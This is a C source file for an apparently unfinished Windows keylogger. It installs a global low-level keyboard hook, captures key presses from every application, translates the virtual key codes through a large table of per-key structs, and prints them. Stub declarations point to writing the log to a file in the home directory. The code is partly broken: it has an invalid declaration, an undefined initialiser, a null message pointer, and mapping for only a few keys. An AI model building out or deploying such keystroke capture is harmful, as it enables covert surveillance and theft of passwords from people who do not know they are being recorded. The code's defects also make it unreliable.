#include<stdio.h>
#include<Windows.h>
#include<WinUser.h>
#include<math.h>

#define HHOOKISNULL NULL

typedef LRESULT(*Callback)(int, WPARAM, LPARAM);
#define BUFFERSIZE 1024
#define SIZEOFDWORD 2147483647
#define _INFO
#define HOME (const char*)"HOME"

#ifdef _INFO
#define INFO(...)                                                   \
  {                                                                 \
    wprintf(L"[ INFO ] - ");wprintf(L"%ls\n", __VA_ARGS__); \
  }
#endif

#ifdef DEBUG
#define DEBUG(...)                  \
  {                                 \
    wprintf(L"[ DEBUG ] - ");       \
    wprintf(L"%ls\n", __VA_ARGS__); \
  }
#endif

#ifdef _WARNING
#define WARNING(...)                                                      \
  {                                                                       \
    wprintf(L"[ WARNING ] - ");wprintf(L"%ls\n", __VA_ARGS__); \
  }
#endif

#ifdef _ERROR
#define ERROR(...)                                                    \
  {                                                                   \
    wprintf(L"[ ERROR ] - ");wprintf(L"%ls\n", __VA_ARGS__); \
  }
#endif

LRESULT CALLBACK LowLevelKeyboardProc(_In_ int nCode, _In_ WPARAM wParam,
                                      _In_ LPARAM lParam);
//https://learn.microsoft.com/en-us/windows/win32/inputdev/virtual-key-codes
typedef struct virtualKeyCodes {
  struct _VK_BACK {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BACK_;

  struct _VK_TAB {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_TAB_;

  struct _VK_CLEAR {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_CLEAR_;

  struct _VK_RETURN {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_RETURN_;

  struct _VK_SHIFT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SHIFT_;

  struct _VK_CONTROL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_CONTROL_;

  struct _VK_MENU {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_MENU_;

  struct _VK_PAUSE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_PAUSE_;

  struct _VK_CAPITAL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_CAPITAL_;

  struct _VK_KANA {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_KANA_;

  struct _VK_HANGUL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_HANGUL_;

  struct _VK_IME_ON {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_IME_ON_;

  struct _VK_JUNJA {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_JUNJA_;

  struct _VK_FINAL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_FINAL_;

  struct _VK_HANJA {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_HANJA_;

  struct _VK_KANJI {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_KANJI_;

  struct _VK_IME_OFF {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_IME_OFF_;

  struct _VK_ESCAPE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_ESCAPE_;

  struct _VK_CONVERT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_CONVERT_;

  struct _VK_NONCONVERT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NONCONVERT_;

  struct _VK_ACCEPT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_ACCEPT_;

  struct _VK_MODECHANGE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_MODECHANGE_;

  struct _VK_SPACE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_SPACE_;

  struct _VK_NEXT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_NEXT_;

  struct _VK_END {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_END_;

  struct _VK_HOME {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_HOME_;

  struct _VK_LEFT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_LEFT_;

  struct _VK_UP {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_UP_;

  struct _VK_RIGHT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_RIGHT_;

  struct _VK_DOWN {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_DOWN_;

  struct _VK_SELECT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SELECT_;

  struct _VK_PRINT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_PRINT_;

  struct _VK_EXECUTE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_EXECUTE_;

  struct _VK_SNAPSHOT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SNAPSHOT_;

  struct _VK_INSERT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_INSERT_;

  struct _VK_DELETE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_DELETE_;

  struct _VK_HELP {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_HELP_;

  struct _0 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_0_;

  struct _1 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_1_;

  struct _2 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_2_;

  struct _3 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_3_;

  struct _4 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_4_;

  struct _5 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_5_;

  struct _6 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_6_;

  struct _7 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_7_;

  struct _8 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_8_;

  struct _9 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_9_;

  struct A {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }A_;

  struct B {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }B_;

  struct C {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }C_;

  struct D {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }D_;

  struct E {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }E_;

  struct F {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }F_;

  struct G {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }G_;

  struct H {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }H_;

  struct I {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }I_;

  struct J {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }J_;

  struct K {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }K_;

  struct L {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }L_;

  struct M {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }M_;

  struct N {
    DWORD hexaDecimalKeyCode;
   WCHAR keyString[BUFFERSIZE];
  }N_;

  struct O {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }O_;

  struct P {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }P_;

  struct Q {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }Q_;

  struct R {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }R_;

  struct S {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }S_;

  struct T {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }T_;

  struct U {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }U_;

  struct V {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }V_;

  struct W {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }W_;

  struct X {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }X_;

  struct Y {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }Y_;

  struct Z {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }Z_;

  struct _VK_LWIN {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LWIN_;

  struct _VK_RWIN {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_RWIN_;

  struct _VK_APPS {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_APPS_;

  struct _VK_SLEEP {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SLEEP_;

  struct _VK_NUMPAD0 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD0_;

  struct _VK_NUMPAD1 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD1_;

  struct _VK_NUMPAD2 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD2_;

  struct _VK_NUMPAD3 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD3_;

  struct _VK_NUMPAD4 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD4_;

  struct _VK_NUMPAD5 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD5_;

  struct _VK_NUMPAD6 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD6_;

  struct _VK_NUMPAD7 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD7_;

  struct _VK_NUMPAD8 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD8_;

  struct _VK_NUMPAD9 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD9_;

  struct _VK_MULTIPLY {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_MULTIPLY_;

  struct _VK_ADD {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_ADD_;

  struct _VK_SEPARATOR {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SEPARATOR_;

  struct _VK_SUBTRACT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SUBTRACT_;

  struct _VK_DECIMAL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_DECIMAL_;

  struct _VK_DIVIDE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_DIVIDE_;

  struct _VK_F1 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F1_;

  struct _VK_F2 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F2_;

  struct _VK_F3 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F3_;

  struct _VK_F4 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F4_;

  struct _VK_F5 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F5_;

  struct _VK_F6 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F6_;

  struct _VK_F7 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F7_;

  struct _VK_F8 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F8_;

  struct _VK_F9 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F9_;

  struct _VK_F10 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F10_;

  struct _VK_F11 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F11_;

  struct _VK_F12 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F12_;

  struct _VK_F13 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F13_;

  struct _VK_F14 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F14_;

  struct _VK_F15 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F15_;
  
  struct _VK_F16 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F16_;

  struct _VK_F17 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F17_;

  struct _VK_F18 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F18_;

  struct _VK_F19 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F19_;

  struct _VK_F20 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F20_;

  struct _VK_F21 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F21_;

  struct _VK_F22 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F22_;

  struct _VK_F23 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F23_;

  struct _VK_F24 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F24_;

  struct _VK_NUMLOCK {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMLOCK_;

  struct _VK_SCROLL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SCROLL_;

  struct _VK_LSHIFT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LSHIFT_;

  struct _VK_RSHIFT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_RSHIFT_;

  struct _VK_LCONTROL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LCONTROL_;

  struct _VK_RCONTROL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_RCONTROL_;

  struct _VK_LMENU {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LMENU_;

  struct _VK_RMENU {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_RMENU_;

  struct _VK_BROWSER_BACK {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_BACK_;

  struct _VK_BROWSER_FORWARD {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_FORWARD_;

  struct _VK_BROWSER_REFRESH {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_REFRESH_;

  const struct _VK_BROWSER_STOP {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_STOP_;

  struct _VK_BROWSER_SEARCH {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_SEARCH_;

  struct _VK_BROWSER_FAVORITES {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_FAVORITES_;

  struct _VK_BROWSER_HOME {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_HOME_;
  
  struct _VK_VOLUME_MUTE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_VOLUME_MUTE_;

  struct _VK_VOLUME_DOWN {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_VOLUME_DOWN_;

  struct _VK_VOLUME_UP {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_VOLUME_UP_;

  struct _VK_MEDIA_NEXT_TRACK {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_MEDIA_NEXT_TRACK_;

  struct _VK_MEDIA_PREV_TRACK {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_MEDIA_PREV_TRACK_;

  struct _VK_MEDIA_STOP {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_MEDIA_STOP_;

  struct _VK_MEDIA_PLAY_PAUSE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_MEDIA_PLAY_PAUSE_;

  struct _VK_LAUNCH_MAIL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LAUNCH_MAIL_;

  struct _VK_LAUNCH_MEDIA_SELECT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LAUNCH_MEDIA_SELECT_;

  struct _VK_LAUNCH_APP1 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LAUNCH_APP1_;

  struct _VK_LAUNCH_APP2 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LAUNCH_APP2_;

  struct _VK_OEM_1 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_1_;

  struct _VK_OEM_PLUS {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_PLUS_;

  struct _VK_OEM_COMMA {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_COMMA_;

  struct _VK_OEM_MINUS {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_MINUS_;

  struct _VK_OEM_PERIOD {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_PERIOD_;

  struct _VK_OEM_2 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_2_;

  struct _VK_OEM_3 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_3_;

  struct _VK_OEM_4 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_4_;

  struct _VK_OEM_5 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_5_;

  struct _VK_OEM_6 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_6_;

  struct _VK_OEM_7 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_7_;

  struct _VK_OEM_8 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_8_;

  struct _VK_PROCESSKEY {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_PROCESSKEY_;

  struct _VK_CRSEL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_CRSEL_;

  struct _VK_EREOF {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_EREOF_;

  struct _VK_ZOOM {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_ZOOM_;

  struct _VK_PA1 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_PA1_;

  struct _VK_OEM_CLEAR {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_CLEAR_;
}V;

void decimalToHexadecimal(DWORD);
void mapVirtualKeyToPhysicalKey(DWORD, V);
void initialiseVirtualKeyCodes(V*);
void writeToFile;
inline char* getHomeDirectory();         // use in general
char* getHomeDirectoryWindowsSpecific(); //used in windows environment if 'getHomeDirectory' returns Null for some reason


V VIRTUALKEYCODES = {0};

int __cdecl wmain(_In_ int argc, _In_ wchar_t* argv[]) { 
  Callback key = &LowLevelKeyboardProc;
  BOOL getMessageReturnValue;
  LPMSG MSG = {0};
  initialiseVirtualKeyCodes(&VIRTUALKEYCODES);
  //VIRTUALKEYCODES.
  //register our callback
  HHOOK hook = SetWindowsHookEx(WH_KEYBOARD_LL, key, NULL, 0);
  if (hook == NULL) {
      #ifdef _ERROR
    ERROR(L"Something went wrong");
    #endif
    exit(-1);
  } else {
#ifdef DEBUG
    DEBUG(L"Registered callback");
    #endif
  }

  //The system calls this function(LowLevelKeyboardProc or other) whenever an application calls the GetMessage
  while ((getMessageReturnValue = GetMessage(MSG, NULL, 0x0100, WM_KEYLAST))) {
    if (getMessageReturnValue == FALSE || getMessageReturnValue == -1) {
        //something bad happened
      exit(-1);
    }
    if (TranslateMessage(MSG) == FALSE) {
        #ifdef _WARNING
      WARNING(
          L"message is not translated (that is, a character message is not "
          "posted to the thread's message queue)");
      #endif
    }
    DispatchMessage(MSG);
  }

  //terminate
  UnhookWindowsHookEx(hook);

  return 0;
  
}

LRESULT CALLBACK LowLevelKeyboardProc(_In_ int nCode, _In_ WPARAM wParam,
    _In_ LPARAM lParam) {
    //following documentation
  LPKBDLLHOOKSTRUCT lowLevelKeyboardInputEvent = NULL;
    wchar_t infoBuffer[BUFFERSIZE];
  INT16 returnLengthOfBuffer;
  /*char warningBuffer[BUFFERSIZE];
    char errorBuffer[BUFFERSIZE];*/
  if (nCode < 0) {
      return CallNextHookEx(HHOOKISNULL, nCode, wParam, lParam);
  }
  //check if nCode return something meaningful else return
  if (nCode == HC_ACTION) {
      #ifdef DEBUG
    DEBUG(
        L"The wParam and lParam parameters contain information about a keyboard "
        "message\n");
    #endif
  } else {
      #ifdef _WARNING
    WARNING(L"Nothing here");
    #endif
    return CallNextHookEx(HHOOKISNULL, nCode, wParam, lParam);
  }

  //get identifier of the keyboard message, only care about 'WM_KEYDOWN = 0x0100'
  switch (wParam) {
    case WM_KEYDOWN:
        #ifdef DEBUG
      DEBUG(L"Nonsystem key is pressed. A nonsystem key is a key that is pressed when the ALT key is not pressed.\n");
      #endif
      //retrieve only keys pressed, and can write to file
      lowLevelKeyboardInputEvent = lParam;
      #ifdef EXTRA
      returnLengthOfBuffer = swprintf(infoBuffer,sizeof(infoBuffer),L"Virtual Code: %d", lowLevelKeyboardInputEvent->vkCode);
      if (!(returnLengthOfBuffer >= 0 &&
          returnLengthOfBuffer <= (INT16)sizeof(infoBuffer))) {
          #ifdef _ERROR
        ERROR(L"Buffer capacity not enough");
        #endif
        exit(-1);
      }
      *(infoBuffer + returnLengthOfBuffer + 1) = L'\0';
      INFO(infoBuffer);
      #endif
      //decimalToHexadecimal(lowLevelKeyboardInputEvent->vkCode);
      mapVirtualKeyToPhysicalKey(lowLevelKeyboardInputEvent->vkCode,VIRTUALKEYCODES);
      //time for translations

      break;
    case WM_KEYUP:
        #ifdef DEBUG
      DEBUG(L"Nonsystem key is released. A nonsystem key is a key that is pressed when the ALT key is not pressed, or a keyboard key that is pressed when a window has the keyboard focus.");
      #endif
      break;
    case WM_SYSKEYDOWN:
#ifdef DEBUG
      DEBUG(L"User pressed the F10 key (which activates the menu bar) or holds down the ALT key and then presses another key. It also occurs when no window currently has the keyboard focus; in this case, the WM_SYSKEYDOWN message is sent to the active window. The window that receives the message can distinguish between these two contexts by checking the context code in the lParam parameter.");
      #endif
      break;
    case WM_SYSKEYUP:
#ifdef DEBUG
      DEBUG(L"User released a key that was pressed while the ALT key was held down. It also occurs when no window currently has the keyboard focus; in this case, the WM_SYSKEYUP message is sent to the active window. The window that receives the message can distinguish between these two contexts by checking the context code in the lParam parameter.");
      #endif
      break;

    default:
      break;
  }
  return CallNextHookEx(HHOOKISNULL, nCode, wParam, lParam);

}

void decimalToHexadecimal(DWORD decimalValue) { 
    
    char hexadecimal[BUFFERSIZE];
  snprintf(hexadecimal,sizeof(hexadecimal), "%x", decimalValue);
    printf("%s", hexadecimal);
}

void mapVirtualKeyToPhysicalKey(DWORD keycode,V VIRTUALKEYCODES) { 
     if(keycode == VIRTUALKEYCODES._VK_BACK_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._VK_BACK_.keyString);
     }else if(keycode == VIRTUALKEYCODES._VK_TAB_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._VK_TAB_.keyString);
     }else if(keycode == VIRTUALKEYCODES._VK_CLEAR_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._VK_CLEAR_.keyString);
     }else if(keycode == VIRTUALKEYCODES._VK_SPACE_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._VK_SPACE_.keyString);
     }else if(keycode == VIRTUALKEYCODES._VK_LEFT_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._VK_LEFT_.keyString);
     }else if(keycode == VIRTUALKEYCODES._VK_UP_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._VK_UP_.keyString);
     }else if(keycode == VIRTUALKEYCODES._VK_RIGHT_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._VK_RIGHT_.keyString);
     }else if(keycode == VIRTUALKEYCODES._VK_DOWN_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._VK_DOWN_.keyString);
     }else if(keycode == VIRTUALKEYCODES._0_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._0_.keyString);
     }else if(keycode == VIRTUALKEYCODES._1_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._1_.keyString);
     }else if(keycode == VIRTUALKEYCODES._2_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._2_.keyString);
     }else if(keycode == VIRTUALKEYCODES._3_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._3_.keyString);
     }else if(keycode == VIRTUALKEYCODES._4_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._4_.keyString);
     }else if(keycode == VIRTUALKEYCODES._5_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._5_.keyString);
     }else if(keycode == VIRTUALKEYCODES._6_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._6_.keyString);
     }else if(keycode == VIRTUALKEYCODES._7_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._7_.keyString);
     }else if(keycode == VIRTUALKEYCODES._8_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._8_.keyString);
     }else if(keycode == VIRTUALKEYCODES._9_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES._9_.keyString);
     }else if(keycode == VIRTUALKEYCODES.A_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES.A_.keyString);
     }else if(keycode == VIRTUALKEYCODES.B_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES.B_.keyString);
     }else if(keycode == VIRTUALKEYCODES.C_.hexaDecimalKeyCode){
      INFO(VIRTUALKEYCODES.C_.keyString);
     }/*else{
       printf("keycode: %d", keycode);
       printf("Virtualkeycode: %d", VIRTUALKEYCODES.C_.hexaDecimalKeyCode);
       INFO(VIRTUALKEYCODES.C_.keyString);
     }*/

      
}

